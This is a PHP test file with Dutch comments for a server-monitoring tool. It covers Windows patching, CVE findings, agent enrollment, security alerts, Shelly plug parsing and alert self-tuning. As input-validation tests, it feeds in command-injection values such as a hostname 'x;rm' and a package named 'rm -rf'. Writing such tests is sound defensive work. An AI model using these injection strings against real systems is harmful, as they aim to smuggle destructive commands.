Patch::fromAgent($p4h, ['patch' => ['mgr' => 'wu', 'avail' => 2, 'sec' => 1, 'rb' => false, 'list' => [['KB5034441', '2026-11 Cumulatieve update', true, 'Security Updates'], ['KB890830', 'MSRT', false, 'Update Rollups']]]], $p4st, now());
ok(Patch::blocked($p4h) === null && Patch::info($p4h)['sec'] === 1 && Patch::info($p4h)['mgr'] === 'wu', 'Windows Update in Updates: 2 klaar, 1 beveiliging');
$p4r = Patch::request($p4h, 'security', 'admin');
$p4a = Vulns::agentReport($p4h, []);
ok($p4r === true && ($p4a['pkg_upgrade']['mode'] ?? '') === 'security' && ($p4a['pkg_upgrade']['pkgs'] ?? null) === [], 'Windows: beveiligingsupdates installeren gaat als opdracht naar de agent');
Vulns::upgradeProgress($p4h, ['id' => $p4a['pkg_upgrade']['id'], 'done' => 1, 'ok' => true, 'log_b64' => base64_encode("2026-11 Cumulatieve update: gelukt")]);
$p4s = json_decode((string) q('SELECT vuln_upgrade_status FROM hosts WHERE id = ?', [$p4])->fetchColumn(), true);
ok(($p4s['state'] ?? '') === 'ok' && !q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$p4])->fetchColumn(), 'Windows: uitkomst van installeren verwerkt');
ok(str_contains((string) Vulns::upgradeBlocked($p4h), 'Windows Update'), 'Windows: losse pakketten bijwerken via Kwetsbaarheden kan niet (dat gaat via Updates)');
// 1.316.0: kwetsbaarheden op Windows = ontbrekende beveiligingsupdates met hun CVE's
$p4v = setting('vuln_enabled', '0');
save_setting('vuln_enabled', '1');
Vulns::agentReport($p4h, ['win_vulns' => ['at' => time(), 'list' => [['KB5034441', '2026-11 Cumulatieve update', 'Critical', ['CVE-2026-21001', 'CVE-2026-21002', 'x']], ['rm -rf', 'x', 'Low', ['CVE-2026-1111']]]]]);
$p4f = q('SELECT package, cve, fixed_version FROM vuln_findings WHERE host_id = ? ORDER BY cve', [$p4])->fetchAll();
$p4i = q('SELECT mgr, scanned_at FROM vuln_inventory WHERE host_id = ?', [$p4])->fetch();
ok(count($p4f) === 2 && $p4f[0]['package'] === 'KB5034441' && $p4f[0]['fixed_version'] === 'KB5034441' && ($p4i['mgr'] ?? '') === 'wu' && $p4i['scanned_at'] !== null
    && (int) q("SELECT severity FROM vuln_cve WHERE cve = 'CVE-2026-21001'")->fetchColumn() === 4, 'Windows: ontbrekende beveiligingsupdate wordt kwetsbaarheden (CVE, KB, ernst van Microsoft), zonder OSV-scan');
Vulns::agentReport($p4h, ['win_vulns' => ['at' => time(), 'list' => []]]);
ok(!q('SELECT COUNT(*) FROM vuln_findings WHERE host_id = ?', [$p4])->fetchColumn() && (int) q('SELECT COUNT(*) FROM vuln_resolved WHERE host_id = ?', [$p4])->fetchColumn() === 2,
    'Windows: update geïnstalleerd = kwetsbaarheden opgelost');
save_setting('vuln_enabled', $p4v);
q('DELETE FROM hosts WHERE id = ?', [$p4]);
save_setting('patch_on', $p4prev);

// 1.317.0: uitrolcodes (veel Windows-servers via groepsbeleid)
ok(is_string(AgentEnroll::create(['nets' => '10.0.0.0/33'], 'admin')) && is_string(AgentEnroll::create(['nets' => 'geen-net'], 'admin')), 'uitrolcode: ongeldig netwerk geweigerd');
$en = AgentEnroll::create(['name' => 'unit', 'max' => 2, 'days' => 5, 'nets' => '192.0.2.0/24', 'grp' => 'Kantoor'], 'admin');
$enRow = AgentEnroll::find(AgentCrypto::keyId(AgentEnroll::key($en['code'])));
ok(is_array($enRow) && (int) $enRow['max_hosts'] === 2 && (int) $enRow['used'] === 0 && !str_contains(json_encode(AgentEnroll::all()), $en['code'])
    && !str_contains((string) q('SELECT CONCAT_WS(" ", name, kid, ekey) FROM agent_enroll WHERE id = ?', [$en['id']])->fetchColumn(), $en['code']),
    'uitrolcode: alleen de afgeleide sleutel bewaard, de code zelf niet');
ok(AgentEnroll::find(AgentCrypto::keyId(AgentEnroll::key(strtolower(str_replace('-', '', $en['code']))))) !== null, 'uitrolcode: kleine letters en zonder streepjes werkt ook');
$e1 = AgentEnroll::enroll($enRow, ['hostname' => 'WIN-UNIT-E1', 'os' => 'windows'], '198.51.100.5');
$e2 = AgentEnroll::enroll($enRow, ['hostname' => 'win-unit-e1', 'os' => 'linux'], '192.0.2.50');
$e3 = AgentEnroll::enroll($enRow, ['hostname' => 'win-unit-e1', 'os' => 'windows'], '192.0.2.50');
ok(is_string($e1) && is_string($e2) && is_array($e3) && $e3['name'] === 'win-unit-e1' && $e3['os'] === 'windows' && $e3['grp'] === 'Kantoor' && $e3['mode'] === 'agent',
    'uitrolcode: alleen vanaf de netwerken, alleen voor Windows; maakt de server aan met de computernaam en de groep');
$enRow = AgentEnroll::find($enRow['kid']);
ok(is_string(AgentEnroll::enroll($enRow, ['hostname' => 'WIN-UNIT-E1', 'os' => 'windows'], '192.0.2.51')) && is_string(AgentEnroll::enroll($enRow, ['hostname' => 'x;rm', 'os' => 'windows'], '192.0.2.51')),
    'uitrolcode: een bestaande servernaam wordt nooit overgenomen, en geen rare namen');
AgentEnroll::enroll($enRow, ['hostname' => 'win-unit-e2', 'os' => 'windows'], '192.0.2.52');
$enRow = AgentEnroll::find($enRow['kid']);
ok(is_string(AgentEnroll::enroll($enRow, ['hostname' => 'win-unit-e3', 'os' => 'windows'], '192.0.2.53')), 'uitrolcode: op na het maximum');
AgentEnroll::revoke((int) $en['id'], 'admin');
ok(AgentEnroll::find($enRow['kid']) === null, 'uitrolcode ingetrokken = niet meer geldig');
q("DELETE FROM hosts WHERE name IN ('win-unit-e1', 'win-unit-e2')");
q('DELETE FROM agent_enroll');

// 1.318.0: de Windows-agent (0.x) wordt voor sleutels, adressen en de reserve niet met Linux-nummers (1.x) vergeleken
ok(AgentCrypto::capVersion('0.2.0', 'windows') === AgentCrypto::OWNKEY_MIN && AgentCrypto::capVersion('0.6.0', 'windows') === Reserve::AGENT_MIN
    && AgentCrypto::capVersion('1.40.0', 'linux') === '1.40.0' && AgentCrypto::capVersion(null, 'windows') === null,
    'Windows-agent: eigen sleutel vanaf de eerste versie, overstappen en reserve vanaf 0.6.0; Linux ongewijzigd');
q("INSERT INTO hosts (name, address, mode, os, agent_version) VALUES ('win-unit6', '192.0.2.16', 'agent', 'windows', '0.6.0')");
$w6 = (int) db()->lastInsertId();
q("UPDATE hosts SET agent_url_want = 'https://nieuw.voorbeeld' WHERE id = ?", [$w6]);
$w6h = q('SELECT * FROM hosts WHERE id = ?', [$w6])->fetch();
$w6u = agent_url_report($w6h, ['url' => 'https://oud.voorbeeld', 'os' => 'windows'], AgentCrypto::capVersion('0.6.0', 'windows'), true);
$w6o = agent_url_report($w6h, ['url' => 'https://oud.voorbeeld', 'os' => 'windows'], AgentCrypto::capVersion('0.5.0', 'windows'), true);
ok(($w6u['url'] ?? '') === 'https://nieuw.voorbeeld' && $w6o === null, 'Windows-agent 0.6.0 krijgt de opdracht om over te stappen, 0.5.0 niet');
// 1.427.1: Go-agent op Linux zonder url_pin (vóór 0.54.1): de oude melding van de bash-agent gaat weg; met url_pin bewaard
$oldPin = 'sha256//' . str_repeat('A', 43) . '=';
q('UPDATE hosts SET agent_url_want = NULL, agent_url_pin = ? WHERE id = ?', [$oldPin, $w6]);
agent_url_report($w6h, ['url' => 'https://oud.voorbeeld', 'os' => 'linux', 'go' => 1], AgentCrypto::capVersion('0.54.0', 'linux'), true);
$gp1 = q('SELECT agent_url_pin FROM hosts WHERE id = ?', [$w6])->fetchColumn();
agent_url_report($w6h, ['url' => 'https://oud.voorbeeld', 'os' => 'linux', 'go' => 1, 'url_pin' => $oldPin], AgentCrypto::capVersion('0.54.1', 'linux'), true);
$gp2 = q('SELECT agent_url_pin FROM hosts WHERE id = ?', [$w6])->fetchColumn();
ok($gp1 === null && $gp2 === $oldPin, 'Go-agent op Linux: zonder url_pin geen oude vingerafdruk, met url_pin bewaard');
q('DELETE FROM hosts WHERE id = ?', [$w6]);

// 1.319.0: levensteken van de bewaker bij "agent stil": de server leeft, en waarom de agent niet rapporteert
q("INSERT INTO hosts (name, address, mode, agent_seen) VALUES ('alive-unit', '192.0.2.30', 'agent', ?)", [date('Y-m-d H:i:s', time() - 900)]);
$al = (int) db()->lastInsertId();
$alh = q('SELECT * FROM hosts WHERE id = ?', [$al])->fetch();
q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'timing', ?, ?)", [$al, json_encode(['total' => 200000, 'parts' => ['containers' => 95000, 'suricata' => 41000, 'cpu' => 300]]), now()]);
ok(AgentQueue::alive($alh, ['alive' => 1, 'run' => 720, 'err' => "curl 28\ntime-out", 'act' => 'ronde hing, gestopt', 'load' => '7.20 6.10 5.00']), 'levensteken bewaard');
$aw = Checks::staleWhy($alh);
ok(str_contains($aw, 'de server leeft') && str_contains($aw, 'er loopt al 12 min een ronde') && str_contains($aw, 'containers 95 s, suricata 41 s')
    && str_contains($aw, 'laatste fout: curl 28 time-out') && str_contains($aw, 'bewaker: ronde hing, gestopt'), 'agent stil met de reden van de bewaker: ronde loopt, traagste onderdelen, fout');
$aStale = Checks::agentStale($alh);
ok(($aStale['status'] ?? null) === STATUS_CRIT && strtotime((string) q('SELECT agent_seen FROM hosts WHERE id = ?', [$al])->fetchColumn()) < time() - 800, 'levensteken telt niet als rapport: agent blijft stil');
q("UPDATE agent_data SET updated_at = ? WHERE host_id = ? AND metric = 'alive'", [date('Y-m-d H:i:s', time() - 600), $al]);
ok(!str_contains(Checks::staleWhy($alh), 'de server leeft'), 'oud levensteken (10 min): niet meer genoemd');
q('DELETE FROM hosts WHERE id = ?', [$al]);

// 1.320.0: het beveiligingskanaal
$scPrev = [];
foreach (['sec_ch_on', 'sec_ch_kinds', 'sec_ch_night', 'sec_ch_classic', 'sec_ch_web', 'sec_ch_mail', 'sec_ch_ha', 'ids_enabled'] as $k) {
    $scPrev[$k] = setting($k, '');
}
ok(is_string(SecChannel::save(['ha' => 1, 'ha_url' => 'https://ha.voorbeeld:8123', 'ha_service' => 'mobile_app_x'])) && is_string(SecChannel::save(['ha_url' => 'ftp://x']))
    && is_string(SecChannel::save(['ha_service' => 'persistent_notification'])), 'beveiligingskanaal: Home Assistant alleen met adres, mobile_app_-telefoon en token');
ok(SecChannel::save(['on' => 1, 'mode' => 'action', 'kinds' => ['iso', 'malware', 'edr', 'login', 'unhandled', 'nep'], 'classic' => 0, 'web' => 0, 'mail' => 0,
    'ha_url' => 'https://ha.voorbeeld:8123', 'ha_service' => 'notify.mobile_app_iphone', 'ha_token' => str_repeat('a', 40)]) === null
    && setting('sec_ch_ha_service', '') === 'mobile_app_iphone' && SecChannel::kinds() === ['iso', 'malware', 'edr', 'login', 'unhandled']
    && SecChannel::settings()['ha_token'] === true && !str_contains(json_encode(SecChannel::settings()), str_repeat('a', 40)), 'beveiligingskanaal opslaan: soorten, telefoon, token nooit terug naar de browser');
ok(SecChannel::kindOf(['severity' => 2, 'type' => 'webshell']) === 'edr' && SecChannel::kindOf(['severity' => 2, 'type' => 'ransom']) === 'malware'
    && SecChannel::kindOf(['severity' => 2, 'type' => 'win_group']) === 'login' && SecChannel::kindOf(['severity' => 1, 'type' => 'webshell']) === null,
    'beveiligingskanaal: soort per incident (alleen critical)');
save_setting('sec_ch_night', '1');
ok(SecChannel::wants('malware', 3) && !SecChannel::wants('login', 3) && SecChannel::wants('login', 14), "beveiligingskanaal: 's nachts alleen het ergste");
save_setting('sec_ch_night', '0');
save_setting('ids_enabled', '1');
q("INSERT INTO hosts (name, address, mode) VALUES ('sec-unit', '192.0.2.60', 'agent')");
$scH = (int) db()->lastInsertId();
q("INSERT INTO ids_state (host_id, baseline_until, fim_epoch) VALUES (?, ?, ?)", [$scH, date('Y-m-d H:i:s', time() - 60), time()]);
$scA0 = (int) q('SELECT COUNT(*) FROM alerts')->fetchColumn();
Ids::raise(q('SELECT * FROM hosts WHERE id = ?', [$scH])->fetch(), 2, 'webshell', 'k1', 'Webshell gevonden', '/var/www/x.php');
$scRow = q('SELECT * FROM sec_alerts WHERE host_id = ? ORDER BY id DESC LIMIT 1', [$scH])->fetch();
ok($scRow && $scRow['kind'] === 'edr' && str_starts_with($scRow['title'], '🚨') && (int) q('SELECT COUNT(*) FROM alerts')->fetchColumn() === $scA0 + 1,
    'webshell gaat via het beveiligingskanaal (één melding, niet ook gewoon)');
ok(count(array_filter(SecChannel::active(), static fn($a) => $a['id'] === (int) $scRow['id'])) === 1, 'beveiligingskanaal: wacht op bevestiging');
q('UPDATE sec_alerts SET last_sent = ? WHERE id = ?', [date('Y-m-d H:i:s', time() - 400), $scRow['id']]);
SecChannel::cron();
ok((int) q('SELECT sends FROM sec_alerts WHERE id = ?', [$scRow['id']])->fetchColumn() === 2, 'niet bevestigd: na 5 minuten opnieuw');
ok(SecChannel::ack((int) $scRow['id'], 'admin') && !SecChannel::ack((int) $scRow['id'], 'admin') && SecChannel::active() === [], 'Ik kijk ernaar: bevestigd, het herhalen stopt');
$sc2 = SecChannel::raise('iso', 'proef', 'x', null, null, $scH);
q("UPDATE ids_incidents SET status = 'done' WHERE host_id = ?", [$scH]);
q("INSERT INTO sec_alerts (kind, incident_id, host_id, title, body, created_at, last_sent) SELECT 'edr', id, host_id, 'x', 'y', NOW(), NOW() FROM ids_incidents WHERE host_id = ? LIMIT 1", [$scH]);
SecChannel::cron();
ok(!q("SELECT COUNT(*) FROM sec_alerts WHERE host_id = ? AND kind = 'edr' AND ack_at IS NULL", [$scH])->fetchColumn(), 'incident afgehandeld: de beveiligingsmelding stopt vanzelf');
save_setting('sec_ch_on', '0');
Ids::raise(q('SELECT * FROM hosts WHERE id = ?', [$scH])->fetch(), 2, 'webshell', 'k2', 'Webshell 2', '/var/www/y.php');
ok(!q("SELECT COUNT(*) FROM sec_alerts WHERE title LIKE '%Webshell 2%'")->fetchColumn(), 'kanaal uit: gewone IDS-melding');
q('DELETE FROM hosts WHERE id = ?', [$scH]);
q('DELETE FROM sec_alerts');
foreach ($scPrev as $k => $v) {
    save_setting($k, $v);
}
save_setting('sec_ch_ha_token', '');

// 1.321.0: Shelly's: uitlezen (Gen 1, Gen 2, Pro 3EM), oordeel, normaal verbruik leren en afwijkingen
$sh2 = Shelly::parse(['switch:0' => ['output' => true, 'apower' => 412.3, 'voltage' => 230.1, 'aenergy' => ['total' => 1500.0], 'temperature' => ['tC' => 78.2], 'errors' => ['overtemp']],
    'switch:1' => ['output' => false, 'apower' => 0, 'aenergy' => ['total' => 500.0], 'temperature' => ['tC' => 70.0]], 'temperature:100' => ['tC' => 21.0],
    'wifi' => ['rssi' => -58], 'sys' => ['uptime' => 99, 'available_updates' => ['stable' => ['version' => '1.5.0']]]], 2);
ok($sh2['w'] == 412.3 && $sh2['wh'] == 2000.0 && $sh2['tc'] == 78.2 && $sh2['overtemp'] && $sh2['relays'] === [true, false] && $sh2['rssi'] === -58 && $sh2['update'] === '1.5.0',
    'Shelly Gen 2: vermogen en energie opgeteld, warmste interne temperatuur (niet de sensor van de Add-on), oververhitting, relais, update');
$sh3 = Shelly::parse(['em:0' => ['total_act_power' => 1284.0, 'a_act_power' => 612.0, 'b_act_power' => 288.0, 'c_act_power' => 384.0, 'a_voltage' => 231.0],
    'emdata:0' => ['total_act' => 98765.0], 'temperature:0' => ['tC' => 44.0]], 2);
ok($sh3['w'] == 1284.0 && $sh3['phases'] === [612.0, 288.0, 384.0] && $sh3['wh'] == 98765.0 && $sh3['tc'] == 44.0, 'Shelly Pro 3EM: totaal, per fase, energie en temperatuur');
$sh1 = Shelly::parse(['relays' => [['ison' => true]], 'meters' => [['power' => 18.5, 'total' => 600]], 'temperature' => 52.0, 'overtemperature' => true, 'wifi_sta' => ['rssi' => -61],
    'update' => ['has_update' => true, 'new_version' => '1.14.1']], 1);
ok($sh1['w'] == 18.5 && $sh1['wh'] == 10.0 && $sh1['tc'] == 52.0 && $sh1['overtemp'] && $sh1['relays'] === [true] && $sh1['update'] === '1.14.1', 'Shelly Gen 1: vermogen, wattminuten naar Wh, temperatuur, oververhitting');
ok(Shelly::info(['gen' => 3, 'model' => 'S3PM-001', 'ver' => '1.4']) ['gen'] === 3 && Shelly::info(['type' => 'SHPLG-S', 'mac' => 'x'])['gen'] === 1 && Shelly::info(['foo' => 1]) === null,
    'Shelly herkennen: Gen 1, Gen 2+ of geen Shelly');
$shInfo = ['gen' => 2, 'model' => 'SNSW-001P16EU', 'name' => '', 'fw' => '', 'auth' => false];
$shO = Shelly::opts(['options' => json_encode(['pmax' => 300, 'relay' => 1])]);
$shJ = Shelly::judge(['warn_threshold' => 70, 'crit_threshold' => 80], $shO, $shInfo, ['w' => 412.0, 'wh' => null, 'tc' => 72.0, 'overtemp' => false, 'errors' => [], 'relays' => [false], 'v' => null, 'rssi' => null, 'uptime' => null, 'update' => '', 'phases' => []], null);
ok($shJ['status'] === STATUS_CRIT && $shJ['value'] == 72.0 && str_contains($shJ['message'], 'relais staat uit') && str_contains($shJ['message'], 'meer dan 300 W'), 'Shelly-oordeel: relais moet aan (critical), boven de vermogensgrens, temperatuur is de waarde');
$shJ2 = Shelly::judge(['warn_threshold' => 70, 'crit_threshold' => 80], Shelly::opts([]), $shInfo, ['w' => 10.0, 'wh' => null, 'tc' => 40.0, 'overtemp' => true, 'errors' => ['overtemp'], 'relays' => [true], 'v' => null, 'rssi' => null, 'uptime' => null, 'update' => '', 'phases' => []], null);
ok($shJ2['status'] === STATUS_CRIT && str_contains($shJ2['message'], 'oververhitting'), 'Shelly-oordeel: oververhitting van de Shelly zelf is altijd critical');

// Leren en afwijkingen: twee weken een vriezer die elk uur 20 minuten 100 W trekt, en een wasmachine die 's nachts uit is
q("INSERT INTO hosts (name, address, mode) VALUES ('shelly-unit', '192.0.2.70', 'remote')");
$shH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, target, warn_threshold, crit_threshold, interval_sec, enabled) VALUES (?, 'shelly', 'Vriezer', '', 70, 80, 60, 1)", [$shH]);
$shF = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, target, warn_threshold, crit_threshold, interval_sec, enabled) VALUES (?, 'shelly', 'Was', '', 70, 80, 60, 1)", [$shH]);
$shW = (int) db()->lastInsertId();
$shNow = strtotime(date('Y-m-d 03:40:00'));
$shIns = db()->prepare('INSERT INTO shelly_samples (check_id, at, w, wh, tc) VALUES (?, ?, ?, NULL, 30)');
for ($d = 14; $d >= 1; $d--) {
    for ($m = 0; $m < 24 * 60; $m += 2) {
        $t = strtotime(date('Y-m-d 00:00:00', $shNow - $d * 86400)) + $m * 60;
        $shIns->execute([$shF, date('Y-m-d H:i:s', $t), ($m % 60) < 20 ? 100 : 0]);
        $shIns->execute([$shW, date('Y-m-d H:i:s', $t), (int) date('G', $t) < 7 ? 0 : 500]);
    }
}
$shB = Shelly::band($shF, $shNow);
ok(is_array($shB) && $shB['hi'] == 100.0 && $shB['on'] > 0.3 && $shB['on'] < 0.4, 'normaal verbruik per uur van de week geleerd (band en hoe vaak hij aan staat)');
for ($m = 70; $m >= 0; $m -= 1) {
    $shIns->execute([$shF, date('Y-m-d H:i:s', $shNow - $m * 60), 0]);
    $shIns->execute([$shW, date('Y-m-d H:i:s', $shNow - $m * 60), $m <= 20 ? 2100 : 0]);
}
$shA = Shelly::anomaly($shF, Shelly::opts([]), $shNow);
$shA2 = Shelly::anomaly($shW, Shelly::opts([]), $shNow);
ok(($shA['k'] ?? '') === 'zero' && ($shA2['k'] ?? '') === 'on', 'afwijking: de vriezer al een uur 0 W, de wasmachine aan terwijl hij dit uur normaal uit is');
ok(Shelly::anomaly($shW, Shelly::opts(['options' => json_encode(['anom' => 'off'])]), $shNow) === null && Shelly::band($shF, $shNow - 10 * 86400) === null,
    'afwijkingen uit, of nog geen week gemeten: niets melden');

// Een echte rondgang tegen een nagebootste Shelly (Gen 2 en Gen 1)
$shPort = 18000 + random_int(0, 999);
foreach ([2, 1] as $shGen) {
    $shProc = proc_open([PHP_BINARY, '-S', "127.0.0.1:$shPort", SM_ROOT . '/tests/fixtures/shelly-fake.php'], [1 => ['file', '/dev/null', 'w'], 2 => ['file', '/dev/null', 'w']], $shPipes, null, ['SHELLY_GEN' => (string) $shGen] + getenv());
    usleep(400000);
    q("INSERT INTO checks (host_id, type, name, target, warn_threshold, crit_threshold, interval_sec, enabled) VALUES (?, 'shelly', 'Echt', ?, 70, 80, 60, 1)", [$shH, "127.0.0.1:$shPort"]);
    $shC = q('SELECT * FROM checks WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
    $shR = Shelly::check($shC, q('SELECT * FROM hosts WHERE id = ?', [$shH])->fetch());
    $shSt = q('SELECT gen, model FROM shelly_state WHERE check_id = ?', [$shC['id']])->fetch();
    if ($shGen === 2) {
        ok($shR['status'] === STATUS_CRIT && $shR['value'] == 78.2 && str_contains($shR['message'], '412 W') && ($shSt['gen'] ?? 0) == 2, 'Shelly Gen 2 uitgelezen via de lokale API: 412 W, 78,2 °C, oververhitting = critical');
    } else {
        ok($shR['status'] === STATUS_OK && $shR['value'] == 52.0 && str_contains($shR['message'], 'relais uit') && ($shSt['gen'] ?? 0) == 1, 'Shelly Gen 1 uitgelezen: 18,5 W, 52 °C, relais uit');
    }
    proc_terminate($shProc);
    proc_close($shProc);
}
$shOv = Shelly::overview();
ok(count(array_filter($shOv['devices'], static fn($x) => $x['name'] === 'shelly-unit')) >= 2 && isset($shOv['w'], $shOv['anomalies']) && ($shOv['warmest']['tc'] ?? 0) >= 52,
    "overzicht van de Shelly's: apparaten, totaal en de warmste");
$shFound = Shelly::discover('127.0.0.1');
ok($shFound === [], 'zoeken: geen Shelly meer op een adres zonder Shelly');
ok(Shelly::add([['ip' => '192.0.2.71', 'name' => 'Plug', 'pass' => 'x']])['added'] === 1 && Shelly::add([['ip' => '192.0.2.71']])['skipped'] === ['192.0.2.71'],
    'Shelly toevoegen (server + check), niet dubbel');
q("DELETE FROM hosts WHERE name IN ('shelly-unit', 'Plug')");

section('Advies op één plek (1.333.0)');
AdviceHub::forget();
save_setting('hub_state', '{}');
$ahOld = [setting('email_enabled', '0'), setting('backup_freq', 'off')];
save_setting('email_enabled', '0');
$ahAll = AdviceHub::items(true);
$ahIds = array_column($ahAll, 'id');
$ahSt = array_values(array_filter($ahAll, static fn($x) => $x['src'] === 'status'));
ok($ahSt !== [] && !array_filter($ahAll, static fn($x) => !isset($x['id'], $x['src'], $x['sev'], $x['title'], $x['go'], $x['acts']) || !in_array($x['src'], AdviceHub::SOURCES, true)),
    'adviezen uit alle bronnen in één vorm (id, bron, ernst, titel, waar je het regelt, knoppen)');
$ahSev = array_column($ahAll, 'sev');
$ahSorted = $ahSev;
rsort($ahSorted);
ok($ahSev === $ahSorted, 'de belangrijkste adviezen staan bovenaan');
ok(count(array_filter(SetHealth::items(), static fn($i) => in_array($i['status'], ['bad', 'warn'], true))) === count($ahSt)
    && !array_filter($ahSt, static fn($x) => !str_starts_with($x['go'], 'settings/')), 'elke statuscontrole die niet in orde is staat erin, met de kaart in de beheerportal');
ok(!array_filter(AdviceHub::items(false), static fn($x) => in_array($x['src'], ['status', 'start', 'proxy'], true)), 'een gebruiker ziet geen adviezen over de instellingen');
$ahOne = $ahSt[0]['id'];
ok(AdviceHub::set($ahOne, 'later', 'unit') && !in_array($ahOne, array_column(AdviceHub::items(true), 'id'), true) && AdviceHub::hiddenCount() === 1, 'later: het advies is 7 dagen weg');
$ahState = json_decode((string) setting('hub_state', ''), true);
$ahState[$ahOne]['until'] = time() - 10;
save_setting('hub_state', json_encode($ahState));
AdviceHub::forget();
ok(in_array($ahOne, array_column(AdviceHub::items(true), 'id'), true), 'na 7 dagen komt het terug');
ok(AdviceHub::set($ahOne, 'na', 'unit') && !in_array($ahOne, array_column(AdviceHub::items(true), 'id'), true)
    && AdviceHub::set('all', 'open', 'unit') && in_array($ahOne, array_column(AdviceHub::items(true), 'id'), true), 'negeren, en alles weer tonen');
ok(!AdviceHub::set('smart:1', 'later', 'unit') && !AdviceHub::set($ahOne, 'done', 'unit') && !AdviceHub::set('raar', 'na', 'unit'), 'een onbekende bron of status wordt geweigerd');
$ahSum = AdviceHub::summary(true, 2);
ok($ahSum['n'] === count($ahAll) && count($ahSum['top']) === min(2, $ahSum['n']) && $ahSum['high'] === count(array_filter($ahAll, static fn($x) => $x['sev'] === 2)), 'samenvatting voor het dashboard: aantal en de bovenste');
q("INSERT INTO change_log (at, username, ip, kind, ref_id, action, label, auto) VALUES (NOW(), 'cli', '', 'check', 1, 'update', '🔔 Zelf ingesteld: melden na 3', 1)");
$ahLog = (int) db()->lastInsertId();
AdviceHub::forget();
$ahAuto = array_values(array_filter(AdviceHub::items(true), static fn($x) => $x['src'] === 'auto'));
ok(count($ahAuto) === 1 && $ahAuto[0]['go'] === 'logboek' && str_contains($ahAuto[0]['sub'], 'melden na 3'), 'wat RzSense zelf aanpaste staat erbij, met het logboek erachter');
q('DELETE FROM change_log WHERE id = ?', [$ahLog]);
save_setting('email_enabled', $ahOld[0]);
save_setting('hub_state', '{}');
AdviceHub::forget();

section('Zelf instellen (1.334.0)');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('st-unit', '192.0.2.9', 'remote', 1)");
$stH = (int) db()->lastInsertId();
$stMk = static function (string $name) use ($stH): int {
    q("INSERT INTO checks (host_id, type, name, target, interval_sec, enabled, notify_fails) VALUES (?, 'ping', ?, '192.0.2.9', 60, 1, 1)", [$stH, $name]);
    return (int) db()->lastInsertId();
};
[$stA, $stB, $stC] = [$stMk('ruis'), $stMk('lang'), $stMk('stil')];
$stEp = static function (int $id, int $n, int $dur): void {
    for ($i = 1; $i <= $n; $i++) {
        $t = time() - $i * 20000;
        q('INSERT INTO status_changes (check_id, from_status, to_status, message, created_at) VALUES (?, 0, 2, ?, ?)', [$id, 'x', date('Y-m-d H:i:s', $t)]);
        q('INSERT INTO status_changes (check_id, from_status, to_status, message, created_at) VALUES (?, 2, 0, ?, ?)', [$id, 'x', date('Y-m-d H:i:s', $t + $dur)]);
        q("INSERT INTO alerts (check_id, status, title, message, sent_ok, created_at) VALUES (?, 2, 'x', 'x', 1, ?)", [$id, date('Y-m-d H:i:s', $t)]);
    }
};
$stEp($stA, 6, 120);    // zes meldingen, elke keer na 2 minuten weer goed
$stEp($stB, 6, 3600);   // zes meldingen, maar die duurden een uur
$stEpisodes = (new ReflectionMethod('Advice', 'episodes'))->invoke(null, 7);
$stNoise = SelfTune::noise($stEpisodes);
$stRefs = array_column($stNoise, 1);
ok(in_array($stA, $stRefs, true) && !in_array($stB, $stRefs, true) && !in_array($stC, $stRefs, true), 'ruis: alleen de check die vaak meldde en steeds binnen 5 minuten herstelde');
$stRow = array_values(array_filter($stNoise, static fn($p) => $p[1] === $stA))[0];
ok($stRow[0] === 'noise' && $stRow[3]['n'] === 3 && $stRow[3]['cur'] === 1 && $stRow[3]['alerts'] === 6, 'het voorstel: melden na 3 (storingen van 2 minuten bij een meting per minuut)');
$stOld = [setting('self_tune', '1'), setting('noise_auto', '1'), setting('alert_auto', '1'), setting('noise_trial_until', '0'), setting('advice_day', '')];
save_setting('self_tune', '1');
save_setting('noise_auto', '1');
save_setting('noise_trial_until', (string) (time() + 86400));
ok(SelfTune::inTrial() && SelfTune::on('noise') && SelfTune::allowed($stA, 'noise'), 'proefweek loopt; de check mag aangepast worden');
Advice::cron(true);
$stAdv = q("SELECT state FROM advice WHERE kind = 'noise' AND ref_id = ?", [$stA])->fetchColumn();
ok($stAdv === 'open' && (int) q('SELECT notify_fails FROM checks WHERE id = ?', [$stA])->fetchColumn() === 1, 'in de proefweek: alleen een voorstel, de check is niet aangepast');
ok((bool) array_filter(Advice::list(), static fn($a) => $a['kind'] === 'noise' && $a['ref_id'] === $stA && str_contains($a['text'], '6')), 'het voorstel staat in de lijst, met het aantal meldingen');
save_setting('noise_trial_until', (string) (time() - 10));
Advice::cron(true);
$stLog = q('SELECT * FROM change_log WHERE kind = ? AND ref_id = ? ORDER BY id DESC LIMIT 1', ['check', $stA])->fetch();
ok((int) q('SELECT notify_fails FROM checks WHERE id = ?', [$stA])->fetchColumn() === 3 && $stLog && (int) $stLog['auto'] === 1, 'na de proefweek: zelf toegepast, met een regel in het logboek (gemarkeerd als automatisch)');
ok(!SelfTune::allowed($stA, 'noise') && !SelfTune::allowed($stA, 'thresh'), 'hooguit één aanpassing per check per week');
ok((int) q('SELECT enabled FROM checks WHERE id = ?', [$stA])->fetchColumn() === 1 && q('SELECT guard_threshold FROM checks WHERE id = ?', [$stA])->fetchColumn() === null, 'de check staat nog aan en het vangnet is niet aangeraakt');
$stMsg = ChangeLog::undo((int) $stLog['id']);
$stAfter = q('SELECT notify_fails, self_tune, self_off_at FROM checks WHERE id = ?', [$stA])->fetch();
ok((int) $stAfter['notify_fails'] === 1 && (int) $stAfter['self_tune'] === 0 && $stAfter['self_off_at'] !== null && str_contains($stMsg, 'niet meer zelf'),
    'terugdraaien in het logboek: de oude waarde terug, en RzSense stelt deze check niet meer zelf in');
ok(in_array($stA, array_column(SelfTune::manual(), 'id'), true) && !SelfTune::allowed($stA, 'fails'), 'de check staat bij "Hier stel jij zelf in"');
q("UPDATE advice SET state = 'open' WHERE kind = 'noise' AND ref_id = ?", [$stA]);
Advice::cron(true);
ok((int) q('SELECT notify_fails FROM checks WHERE id = ?', [$stA])->fetchColumn() === 1, 'een check die je zelf instelt wordt niet opnieuw aangepast');
ok(SelfTune::resume($stA) && !SelfTune::resume($stA) && !in_array($stA, array_column(SelfTune::manual(), 'id'), true) && SelfTune::allowed($stA, 'noise'), 'weer slim: RzSense mag de check weer instellen');
save_setting('self_tune', '0');
